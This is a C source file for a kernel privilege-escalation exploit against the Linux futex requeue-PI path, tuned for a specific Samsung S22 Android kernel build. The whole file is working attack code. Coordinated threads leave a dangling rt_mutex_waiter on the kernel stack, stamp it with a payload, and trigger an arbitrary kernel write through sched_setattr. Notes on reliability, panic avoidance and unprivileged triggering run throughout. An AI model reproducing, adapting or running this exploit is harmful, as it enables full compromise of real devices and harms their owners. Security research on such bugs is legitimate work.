/*
 * CVE-2026-43499 — S901W / S22, 5.10.168-android12-9-27760517-abS901WVLS4DWL3.
 *
 * Ported from b0q (S22 Ultra, 5.10.226).  The original exp64 binary (armeabi-v7a
 * static PIE, execve'd by the 64-bit preload) is retired: __arm64_compat_sys_setsockopt
 * is a ENOSYS stub on this kernel, so the 32-bit compat stamp path is dead.
 * The waiter, stamper, owner, and consumer all run as 64-bit threads in a single
 * process.  do_stamp_stack() calls native setsockopt (optlen=264) directly.
 *
 * The 64-bit futex path (__arm64_sys_futex — do_futex — futex_wait_requeue_pi)
 * allocates rt_mutex_waiter on the waiter's kernel stack identically to the
 * 32-bit path — the bug is in the kernel futex logic, not the ABI.
 *
 * Payload buffer is still passed via an inherited memfd (argv[1] = decimal fd)
 * for consistency with the 64-bit orchestrator side:
 *
 *   argv[1] = decimal fd of the memfd (buffer: 16 uint64_t words = 128 bytes)
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <signal.h>
#include <time.h>
#include <unistd.h>

#include "utils.h"
#include "exp64/payload.h"

#ifndef pr_debug
#define pr_debug(fmt, ...) ((void)0)
#endif

FILE *g_logfile = NULL;
int g_log_sync;
void log_sync(void) {}
/* ------------------------------------------------------------------ */
/*  Constants                                                          */
/* ------------------------------------------------------------------ */

#define WAITER_WAIT_SEC 5
/* The consumer fires with no settle delay by default
 * (exp64_CONSUMER_DELAY_US overrides) — see consumer_thread. */
#define WAITER_RT_PRIO 99
#define CONSUMER_RT_PRIO 98

/* Payload: EXP_BUFFER_BYTES bytes, layout in exp64/payload.h. */

/* ------------------------------------------------------------------ */
/*  Shared state                                                       */
/* ------------------------------------------------------------------ */

static uint32_t f_wait;
static uint32_t f_pi_target;
static uint32_t f_pi_chain;

/* TWO_REQUEUE=1: first requeue takes the EDEADLK rollback (removes the proxy
 * waiter from pi_target, leaving the waiter's pi_blocked_on dangling); the
 * owner is then signalled to release pi_target so a second requeue hits
 * try_to_take_rt_mutex's "no owner, no waiters" takeit path, which does NOT
 * clear pi_blocked_on and wakes the waiter through requeue_pi_wake_futex
 * (q.rt_waiter = NULL), whose return path skips rt_mutex_cleanup_proxy_lock.
 * That keeps the dangling pointer alive until pselect re-stamps the stack
 * waiter. */
static int g_two_requeue;
static atomic_int g_owner_released;
static atomic_int g_owner_blocking;
static atomic_int g_owner_release_req;

static atomic_int g_waiter_tid;
static atomic_int g_waiter_ready;
static atomic_int g_waiter_waiting;
static atomic_int g_owner_started;
atomic_int g_consumer_go;
atomic_int g_consumer_done;
atomic_int g_stamp_failed;
static uint64_t g_payload_buffer[EXP_BUFFER_WORDS];

/*
 * sched_setattr ABI struct (same layout on 32-bit and 64-bit;
 * the kernel interprets it via the .size field).
 */
struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

static long sched_setattr_rt(int tid, int rt_prio) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = 1 /* SCHED_FIFO */;
  attr.sched_priority = rt_prio;
  return syscall(__NR_sched_setattr, tid, &attr, 0);
}

void do_stamp_stack(uint64_t *buf);

/* ------------------------------------------------------------------ */
/*  PI self-clean                                                      */
/* ------------------------------------------------------------------ */
/*
 * The exploit leaves THIS thread's task->pi_blocked_on dangling to the
 * consumed rt_mutex_waiter on its kernel stack.  Any later PI operation on
 * this task re-walks that stale waiter; if its ->task field is no longer our
 * fake_task, try_to_wake_up() locks a wild p->pi_lock and the kernel panics
 * (observed: queued_spin_lock_slowpath <- try_to_wake_up <- rt_mutex_adjust_
 * prio_chain <- rt_mutex_adjust_pi <- sched_setattr).
 *
 * We clear it with a *legitimate* kernel path instead of writing task_struct
 * (which HARDENED_USERCOPY blocks): blocking on a fresh PI futex makes
 * task_blocks_on_rt_mutex() overwrite pi_blocked_on with a real waiter, and
 * remove_waiter() then sets it to NULL when the lock is acquired
 * (Image remove_waiter @0x19d914: str xzr,[x19,#0x900]).
 *
 * The holder thread is created BEFORE the dangling pointer exists, so no
 * clone() runs while the stale waiter is live.
 */
static uint32_t f_clean;
static pthread_t g_clean_thread;
static atomic_int g_clean_start;
static atomic_int g_clean_ready;
static atomic_int g_clean_entered;
static atomic_int g_clean_done;

static void *clean_holder(void *arg __attribute__((unused))) {
  while (!atomic_load(&g_clean_start))
    usleep(500);
  /* Become f_clean's PI owner so the waiter's LOCK_PI must block. */
  syscall(__NR_futex, &f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&g_clean_ready, 1);
  while (!atomic_load(&g_clean_entered))
    usleep(250);
  /* The waiter has issued LOCK_PI; give it time to reach
     * task_blocks_on_rt_mutex (which overwrites pi_blocked_on), then release
     * so it acquires and remove_waiter() nulls pi_blocked_on.  No deadlock:
     * the holder never waits on the lock after releasing. */
  usleep(20000);
  syscall(__NR_futex, &f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

static void pi_cleanup_self(void) {
  atomic_store(&g_clean_start, 1);
  while (!atomic_load(&g_clean_ready))
    usleep(1000);
  atomic_store(&g_clean_entered, 1);
  /* Blocks; task_blocks_on_rt_mutex overwrites the stale pi_blocked_on,
     * then remove_waiter() nulls it once the holder releases. */
  syscall(__NR_futex, &f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  syscall(__NR_futex, &f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pthread_join(g_clean_thread, NULL);
  pr_info("pi_cleanup: dangling pi_blocked_on nulled\n");
  atomic_store(&g_clean_done, 1);
}

/* Empty handler: SIGUSR1 only exists to break the stamp thread out of
 * pselect6 so it can run pi_cleanup_self().  No SA_RESTART. */
static void sig_noop(int s) {
  (void)s;
}

/* ------------------------------------------------------------------ */
/*  Thread: waiter                                                     */
/* ------------------------------------------------------------------ */

static void *waiter_thread(void *arg __attribute__((unused))) {
  {
    const char *e = getenv("WAITER_CORE");
    pin_to_core(e && *e ? (size_t)atoi(e) : 2);
  }
  int tid = (int)syscall(__NR_gettid);
  atomic_store(&g_waiter_tid, tid);

  /* Pre-create the cleanup holder before any dangling pi_blocked_on exists. */
  if (pthread_create(&g_clean_thread, NULL, clean_holder, NULL) != 0) {
    pr_warning("waiter: cleanup holder spawn failed errno=%d\n", errno);
    return NULL;
  }

  /*
     * FIFO preset is opt-in (exp64_RT=1, e.g. QEMU-root runs).  Default is
     * the unprivileged-device path: the waiter stays in CFS.  The FIFO
     * guards against a CFS task being tick-preempted while parked in its
     * userspace spin — __schedule/put_prev_entity frames reuse its kernel
     * stack and land on the stale waiter (observed under TCG: PAC-signed
     * put_prev_entity LR in waiter->lock).  On real hardware the parked
     * window is microseconds, and each attempt runs in a fresh child, so
     * the residual race is covered by retries.  Must happen before any
     * futex op: once pi_blocked_on exists, a priority change on this task
     * would itself trigger the chain walk.
     */
  if (getenv("exp64_RT")) {
    struct local_sched_attr rt = {
        .size = sizeof(rt),
        .sched_policy = 1 /* SCHED_FIFO */,
        .sched_priority = WAITER_RT_PRIO,
    };
    syscall(__NR_sched_setattr, 0, &rt, 0);
  }

  /* Step 1: lock pi_chain (become PI owner of pi_chain). */
  if (syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("waiter: LOCK_PI(chain) failed errno=%d\n", errno);
    return NULL;
  }

  atomic_store(&g_waiter_ready, 1);

  /* Wait for owner to lock pi_target and block on pi_chain. */
  while (!atomic_load(&g_owner_started))
    usleep(1000);

  /* Step 2: FUTEX_WAIT_REQUEUE_PI.
     * This allocates rt_mutex_waiter on our kernel stack and sets
     * our ->pi_blocked_on to point at it.
     */
  struct timespec now = {0};
  if (syscall(__NR_clock_gettime, CLOCK_MONOTONIC, &now) != 0) {
    now.tv_sec = 0;
    now.tv_nsec = 0;
  }
  int wait_sec = WAITER_WAIT_SEC;
  if (g_two_requeue) wait_sec = 20;
  struct timespec timeout = {
      .tv_sec = now.tv_sec + wait_sec,
      .tv_nsec = now.tv_nsec,
  };

  atomic_store(&g_waiter_waiting, 1);

  pr_info("waiter: FUTEX_WAIT_REQUEUE_PI on f_wait -> pi_target\n");
  syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  pr_info("waiter: WRPI returned errno=%d (110=ETIMEDOUT, 35=EDEADLK)\n", errno);

  /* Step 3: unlock pi_chain.  After this, pi_blocked_on is STILL
     * dangling (the bug: CMP_REQUEUE_PI cleaned main's, not ours).
     * NOH experiment (exp64_DEFER_UNLOCK=1): this UNLOCK_PI is another syscall
     * that runs on the same kernel stack right after WRPI returns, so its frame
     * can clobber the stale rt_mutex_waiter before pselect re-stamps it.
     */
  int defer_unlock = getenv("exp64_DEFER_UNLOCK") != NULL;
  if (!defer_unlock)
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);

  /* Step 4: stamp our own kernel stack with the payload buffer. */
  do_stamp_stack(g_payload_buffer);

  if (defer_unlock)
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);

  /*
     * Chain consumed (do_stamp_stack returns only after g_consumer_done).
     * Null the dangling pi_blocked_on through the legitimate PI-futex path,
     * then park with zero CPU.  After this the stack no longer holds a live
     * pi_blocked_on, so later PI operations cannot re-walk stale state.
     */
  pi_cleanup_self();

  while (1)
    sleep(600);

  return NULL;
}

/* ------------------------------------------------------------------ */
/*  Thread: owner                                                      */
/* ------------------------------------------------------------------ */

static void *owner_thread(void *arg __attribute__((unused))) {
  /* Lock pi_target first. */
  if (syscall(__NR_futex, &f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("owner: LOCK_PI(target) failed errno=%d\n", errno);
    return NULL;
  }

  while (!atomic_load(&g_waiter_ready))
    usleep(1000);

  atomic_store(&g_owner_started, 1);

  /* Try to lock pi_chain -- blocks because waiter holds it.
     * This creates the lock chain needed for the deadlock.
     */
  pr_debug("owner: LOCK_PI(chain) -- will block\n");
  if (g_two_requeue) {
    /* Wait until the waiter is about to enter FUTEX_WAIT_REQUEUE_PI so the
     * ring exists when main issues the first requeue. */
    for (int i = 0; i < 30000 && !atomic_load(&g_waiter_waiting); i++)
      usleep(1000);
    usleep(200000);
    atomic_store(&g_owner_blocking, 1);
    /* Bounded block: the ring only has to exist for the FIRST requeue
     * (EDEADLK rollback).  Poll with short absolute timeouts: the timeout
     * expiry is what makes the owner leave the ring, so main controls the
     * release through g_owner_release_req with at most TWO_REQUEUE_POLL_MS
     * latency. */
    int poll_ms = 300;
    const char *pe = getenv("TWO_REQUEUE_POLL_MS");
    if (pe && *pe) { int v = atoi(pe); if (v > 0 && v < 5000) poll_ms = v; }
    for (;;) {
      struct timespec ots;
      clock_gettime(CLOCK_MONOTONIC, &ots);
      ots.tv_nsec += (long)poll_ms * 1000000L;
      if (ots.tv_nsec >= 1000000000L) { ots.tv_sec++; ots.tv_nsec -= 1000000000L; }
      long r = syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, &ots, NULL, 0);
      if (r == 0)
        break; /* acquired pi_chain (waiter released it) */
      if (atomic_load(&g_owner_release_req))
        break;
    }
  } else {
    syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  }
  pr_info("owner: LOCK_PI(chain) returned errno=%d\n", errno);

  if (g_two_requeue) {
    /* Interrupted by SIGUSR1 (EINTR) so the ring can be broken: release
     * pi_target, leaving owner == NULL and no waiters. */
    syscall(__NR_futex, &f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    atomic_store(&g_owner_released, 1);
    pr_info("owner: pi_target released for second requeue (errno=%d)\n", errno);
  }

  while (1)
    sleep(600);
  return NULL;
}

/* ------------------------------------------------------------------ */
/*  Thread: consumer                                                   */
/* ------------------------------------------------------------------ */

/* 1 = task is sleeping (S/D), 0 = running/other, -1 = unreadable. */
static int thread_sleeping(int tid) {
  char path[64];
  char buf[256];
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return -1;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0)
    return -1;
  buf[n] = 0;
  char *p = strrchr(buf, ')');
  if (!p || p[1] != ' ' || p[2] == 0)
    return -1;
  return (p[2] == 'S' || p[2] == 'D') ? 1 : 0;
}

/* Syscall number the thread is currently blocked in, or -1 if unreadable /
 * running.  pselect6 == 72 on arm64. */
static int thread_syscall(int tid) {
  char path[64];
  char buf[128];
  snprintf(path, sizeof(path), "/proc/self/task/%d/syscall", tid);
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return -1;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0)
    return -1;
  buf[n] = 0;
  if (buf[0] < '0' || buf[0] > '9')
    return -1;
  return atoi(buf);
}

static void *consumer_thread(void *arg __attribute__((unused))) {
  {
    const char *e = getenv("CONSUMER_CORE");
    pin_to_core(e && *e ? (size_t)atoi(e) : 3);
  }
  int tid = 0;
  while (!(tid = atomic_load(&g_waiter_tid)))
    usleep(1000);

  while (!atomic_load(&g_consumer_go) && !atomic_load(&g_stamp_failed))
    __asm__ __volatile__("yield" ::: "memory");

  if (atomic_load(&g_stamp_failed)) {
    pr_warning("consumer: stamp failed (fd layout); not triggering\n");
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }

  /* g_consumer_go is raised *before* pselect6 is issued, so a fixed delay
     * is only a bet on the scheduler.  Poll this thread's state instead:
     * 'S'/'D' means it has already copied the fd_sets into the kernel stack
     * and is blocked inside do_select, i.e. the stamped rt_mutex_waiter is
     * live.  Firing earlier walks nothing (no arb-write) or stale memory
     * (rt_mutex_adjust_prio_chain panic).
     *
     * Fallback when /proc is unreadable: the old fixed 20 ms settle. */
  int parked = -1;
  int in_pselect = 0;
  /* Handoff R8: gating on the pselect6 syscall lowered the hit rate, so the
   * gate is opt-in (EXP_SYSCALL_CHECK=1) and EXP_NO_SYSCALL_CHECK still wins. */
  int need_sc = getenv("EXP_SYSCALL_CHECK") && !getenv("EXP_NO_SYSCALL_CHECK");
  for (int i = 0; i < 2000; i++) {
    if (atomic_load(&g_stamp_failed))
      break;
    parked = thread_sleeping(tid);
    if (parked == 1) {
      if (!need_sc) {
        in_pselect = 1;
        break;
      }
      int sc = thread_syscall(tid);
      if (sc == 72 /* __NR_pselect6 */) {
        in_pselect = 1;
        break;
      }
      if (sc < 0) {
        /* /proc/<tid>/syscall unreadable: best effort, keep old behaviour. */
        in_pselect = 1;
        break;
      }
    }
    usleep(100);
  }
  if (atomic_load(&g_stamp_failed)) {
    pr_warning("consumer: stamp failed before park; not triggering\n");
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }
  if (parked == 1 && in_pselect) {
    const char *d = getenv("exp64_CONSUMER_DELAY_US");
    long delay_us = d ? atol(d) : 0;
    if (delay_us > 0)
      usleep(delay_us);
    pr_info("consumer: waiter parked (pselect6), firing trigger\n");
  } else if (parked < 0) {
    pr_warning("consumer: /proc stat unreadable, fallback 20ms delay\n");
    usleep(20000);
  } else {
    /* Never reached the kernel wait: no arb-write happened.  Fail this
         * attempt cleanly instead of walking an unarmed chain. */
    pr_warning("consumer: waiter never parked; not triggering\n");
    atomic_store(&g_stamp_failed, 1);
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }

  if (atomic_load(&g_stamp_failed) || !atomic_load(&g_consumer_go)) {
    pr_warning("consumer: missed the window\n");
    atomic_store(&g_consumer_done, 1);
    return NULL;
  }

  /*
     * Trigger: an RT-priority DROP (FIFO 99 -> 98) on the waiter:
     * sched_setattr -> __sched_setscheduler -> rt_mutex_adjust_pi
     * -> rt_mutex_adjust_prio_chain step [7] rt_mutex_dequeue(lock, waiter)
     * -> rb_erase_cached(&waiter->tree_entry, &fake_lock->waiters)
     * -> rb_set_parent(child=rb_left, parent=pc&~3) writes fake_fops
     *    into ashmem_misc.fops.
     * The waiter STAYS in RT class the whole time — a CFS transition
     * (SCHED_BATCH) would let the tick preempt it inside sched_setattr's
     * own window and clobber the parked payload (put_prev_entity LR in
     * waiter->lock, observed twice).
     */
  pr_debug("consumer: calling sched_setattr on TID %d\n", tid);
  long ret;
  if (getenv("exp64_RT")) {
    /* RT-priority DROP (FIFO 99 -> 98): the QEMU-root trigger; the
         * waiter stays in RT class, so no tick can clobber the parked
         * payload inside sched_setattr's window (TCG stretches it). */
    ret = sched_setattr_rt(tid, CONSUMER_RT_PRIO);
  } else {
    /* Default trigger — works unprivileged (device shell): any
         * sched_setattr runs rt_mutex_adjust_pi() on the target
         * (S901W sched/core.c, pi=true).  A CFS nice bump needs no
         * privilege and is a REAL change (fresh child per attempt:
         * nice 0 -> 1), so the no-op early return can't skip the pi
         * walk. */
    struct local_sched_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = sizeof(attr);
    attr.sched_policy = 0 /* SCHED_OTHER */;
    attr.sched_nice = 1;
    ret = syscall(__NR_sched_setattr, tid, &attr, 0);
    if (ret != 0 && errno == EPERM)
      ret = sched_setattr_rt(tid, CONSUMER_RT_PRIO);
  }
  pr_info("consumer: trigger ret=%ld errno=%d (%s)\n", ret, errno,
          getenv("exp64_RT") ? "rt-drop" : "cfs-nice");

  atomic_store(&g_consumer_done, 1);

  while (1)
    sleep(600);
  return NULL;
}

/* ------------------------------------------------------------------ */
/*  main                                                               */
/* ------------------------------------------------------------------ */

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  if (argc < 2) {
    pr_warning("usage: %s <buffer_fd>\n", argv[0]);
    return 1;
  }

  /* Read the payload from the inherited memfd (see exp_stack_once). */
  int buf_fd = atoi(argv[1]);
  ssize_t n = pread(buf_fd, g_payload_buffer, EXP_BUFFER_BYTES, 0);
  close(buf_fd);
  if (n != EXP_BUFFER_BYTES) {
    pr_warning("buffer fd %d unreadable: pread=%zd errno=%d\n", buf_fd, n, errno);
    return 1;
  }

  setvbuf(stdout, NULL, _IONBF, 0);
  /* Inherited EXP_LOG=1 makes the stage append to /data/local/tmp/exp.log,
     * so consumer/trigger diagnostics survive a device reboot. */
  open_log();
  pr_info("CVE-2026-43499 WLZ-AN00 pid=%d\n", getpid());

  pthread_t waiter, owner, consumer;

  /* SIGUSR1 (no SA_RESTART) wakes the stamp thread out of pselect6 for
     * pi_cleanup_self(); install before any thread parks. */
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = sig_noop;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = 0;
  sigaction(SIGUSR1, &sa, NULL);

  g_two_requeue = getenv("TWO_REQUEUE") != NULL;

  if (pthread_create(&waiter, NULL, waiter_thread, NULL) != 0 ||
      pthread_create(&owner, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&consumer, NULL, consumer_thread, NULL) != 0) {
    pr_warning("main: thread spawn failed errno=%d\n", errno);
    return 1;
  }

  /* Wait until waiter is inside FUTEX_WAIT_REQUEUE_PI and owner
     * has started (blocked on pi_chain).  Bounded so a dead thread cannot
     * park the whole attempt forever.
     */
  for (int i = 0;
       i < 5000 && (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started));
       i++)
    usleep(1000);
  if (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)) {
    pr_warning("main: waiter/owner did not arm within 5s, aborting\n");
    return 1;
  }

  /* Give the scheduler a moment to settle. */
  usleep(200000);

  if (g_two_requeue) {
    /* The ring must exist before the first requeue: owner blocked on
     * pi_chain (-> EDEADLK rollback). */
    for (int i = 0; i < 30000 && !atomic_load(&g_owner_blocking); i++)
      usleep(1000);
    usleep(300000);
  }

  /*
     * Trigger the deadlock -- CMP_REQUEUE_PI with val=1.
     *
     * This causes rt_mutex_start_proxy_lock to clean the WRONG thread's
     * pi_blocked_on, leaving the waiter's dangling to its kernel stack.
     */
  pr_info("main: FUTEX_CMP_REQUEUE_PI on f_wait -> pi_target\n");
  errno = 0;
  syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
  pr_info("main: CMP_REQUEUE_PI returned errno=%d (35=EDEADLK => remove_waiter path)\n", errno);

  if (g_two_requeue) {
    /* Wait for the owner's polled LOCK_PI(chain) to expire and release
     * pi_target.  The first requeue's EDEADLK rollback already dequeued the
     * proxy waiter, so this release leaves owner == NULL with no waiters and
     * does NOT wake the sleeper. */
    atomic_store(&g_owner_release_req, 1);
    for (int i = 0; i < 4000 && !atomic_load(&g_owner_released); i++)
      usleep(1000);
    pr_info("main: owner released=%d; second requeue\n",
            atomic_load(&g_owner_released));
    uint32_t cmp = *(volatile uint32_t *)&f_wait;
    errno = 0;
    long r2 = syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1,
                      (void *)(uintptr_t)1, &f_pi_target, cmp);
    pr_info("main: second CMP_REQUEUE_PI cmp=%u ret=%ld errno=%d\n",
            cmp, r2, errno);
  }

  /* Wait for the exploit chain to finish (or fail early). */
  for (int i = 0; i < 5000 && !atomic_load(&g_consumer_done); i++)
    usleep(1000);

  /* Break the stamp thread out of pselect6 and wait (bounded) for it to
     * null the dangling pi_blocked_on via pi_cleanup_self(). */
  {
    int wtid = atomic_load(&g_waiter_tid);
    if (wtid > 0)
      syscall(__NR_tgkill, (pid_t)getpid(), wtid, SIGUSR1);
    for (int i = 0; i < 3000 && !atomic_load(&g_clean_done); i++)
      usleep(1000);
  }

  /* The arb-write happens inside the consumer's sched_setattr() walk. */
  usleep(20000);
  pr_info("main: exploit chain complete (pi_clean_done=%d).\n",
          atomic_load(&g_clean_done));

  /* Report completion to the parent through argv[2] (a pipe write end) and
     * then park.
     *
     * pi_blocked_on has now been nulled by pi_cleanup_self(), so this process
     * is no longer a "keeper" for a dangling waiter: it is safe to be reaped.
     * We keep it parked anyway (cheap, avoids a zombie the parent never
     * reaps) so a future cleanup change can never reintroduce the old
     * "tear down a live pi_blocked_on" class of panic. */
  if (atomic_load(&g_stamp_failed)) {
    pr_warning("main: stamp failed; reporting failure (no trigger)\n");
    _exit(1);
  }
  int done_fd = argc > 2 ? atoi(argv[2]) : -1;
  if (done_fd >= 0) {
    ssize_t wr = write(done_fd, "D", 1);
    pr_info("main: reported done fd=%d ret=%zd errno=%d\n", done_fd, wr, errno);
    close(done_fd);
  }

  /* Detach stdio so adbd/parent shell sees EOF and exits immediately. */
  int nd = open("/dev/null", O_RDWR);
  if (nd >= 0) {
    dup2(nd, 0);
    dup2(nd, 1);
    dup2(nd, 2);
    if (nd > 2)
      close(nd);
  }

  for (;;) {
    pause();
  }
  return 0;
}
